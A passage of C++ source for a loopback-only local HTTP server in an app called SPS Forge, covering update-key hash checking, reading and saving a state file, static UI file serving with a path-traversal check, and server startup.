      while (!from_file.empty() && (from_file.back() == '\n' || from_file.back() == '\r' || from_file.back() == ' ')) from_file.pop_back();
      expected = from_file;
    }
    if (key.size() != 26) {
      send_http(client, "200 OK", "application/json", "{\"ok\":false,\"valid\":false,\"error\":\"Update key must be exactly 26 characters.\"}");
      close_sock(client);
      return;
    }
    if (expected.size() != 64) {
      send_http(client, "200 OK", "application/json", "{\"ok\":true,\"valid\":false,\"error\":\"No 64-char SHA-256 hash configured in rust/sps_forge_core/update_key_26_sha256.txt yet.\"}");
      close_sock(client);
      return;
    }
    std::string expected_lower = expected;
    std::transform(expected_lower.begin(), expected_lower.end(), expected_lower.begin(),
                    [](unsigned char c) { return static_cast<char>(std::tolower(c)); });
    std::string actual = sps_sha256::hex_digest(key);
    bool valid = constant_time_equal(actual, expected_lower);
    send_http(client, "200 OK", "application/json", std::string("{\"ok\":true,\"valid\":") + (valid ? "true}" : "false}"));
  } else if (target == "/api/state" && method == "GET") {
    std::string data = read_file(fs::path(g_data_dir) / "state.json");
    if (data.empty()) data = "{}";
    send_http(client, "200 OK", "application/json", data);
  } else if (target == "/api/state" && method == "POST") {
    std::error_code ec;
    fs::create_directories(g_data_dir, ec);
    std::ofstream of(fs::path(g_data_dir) / "state.json", std::ios::binary | std::ios::trunc);
    if (of) of << body;
    send_http(client, "200 OK", "application/json", "{\"ok\":true}");
  } else {
    if (target == "/") target = "/index.html";
    if (target.find("..") != std::string::npos || target.find('\0') != std::string::npos) {
      send_http(client, "403 Forbidden", "text/plain", "Forbidden");
      close_sock(client);
      return;
    }
    fs::path fp = fs::path(g_ui_dir) / target.substr(1);
    std::string content = read_file(fp);
    if (content.empty()) {
      send_http(client, "404 Not Found", "text/plain", "Not Found");
    } else {
      send_http(client, "200 OK", mime_for(fp.string()), content);
    }
  }
  close_sock(client);
}

int main(int argc, char** argv) {
  std::string exe_dir = get_exe_dir(argc > 0 ? argv[0] : ".");
  g_ui_dir = exe_dir + "/ui";
  if (!fs::exists(g_ui_dir)) g_ui_dir = (fs::current_path() / "ui").string();
  g_data_dir = get_data_dir();
  std::error_code ec;
  fs::create_directories(g_data_dir + "/sandbox", ec);
  fs::create_directories(g_data_dir + "/linux-base", ec);
  push_sb_log("[boot]", "SPS Forge v3.0 hardened sandbox ready (strict jail ON, ZIP64 streaming enabled, internet OFF by default).", 0, "system");

#ifdef _WIN32
  WSADATA wsa{};
  if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return 1;
#endif

  sock_t srv = socket(AF_INET, SOCK_STREAM, 0);
  if (srv == kInvalidSock) return 1;
  int opt = 1;
  setsockopt(srv, SOL_SOCKET, SO_REUSEADDR, reinterpret_cast<const char*>(&opt), sizeof(opt));

  sockaddr_in addr{};
  addr.sin_family = AF_INET;
  addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
  addr.sin_port = 0;
  if (bind(srv, reinterpret_cast<sockaddr*>(&addr), sizeof(addr)) != 0) {
    close_sock(srv);
    return 1;
  }
  socklen_t alen = sizeof(addr);
  getsockname(srv, reinterpret_cast<sockaddr*>(&addr), &alen);
  int port = ntohs(addr.sin_port);
  g_port.store(port);
  if (listen(srv, 24) != 0) {
    close_sock(srv);
    return 1;
  }

  std::string url = "http://127.0.0.1:" + std::to_string(port) + "/";
  std::cout << "SPS Forge v3.0 running at " << url << " (" << os_name() << ", sandbox: " << sandbox_backend() << ", net: OFF)\n";
  bool no_open = false;
  for (int i = 1; i < argc; ++i) {
    if (std::string(argv[i]) == "--no-open") no_open = true;
  }
  if (!no_open) open_standalone_window(url);

  while (g_running) {
    sock_t c = accept(srv, nullptr, nullptr);
    if (c == kInvalidSock) break;
    std::thread(handle_client, c).detach();
  }
  close_sock(srv);
#ifdef _WIN32
  WSACleanup();
#endif
  return 0;
}
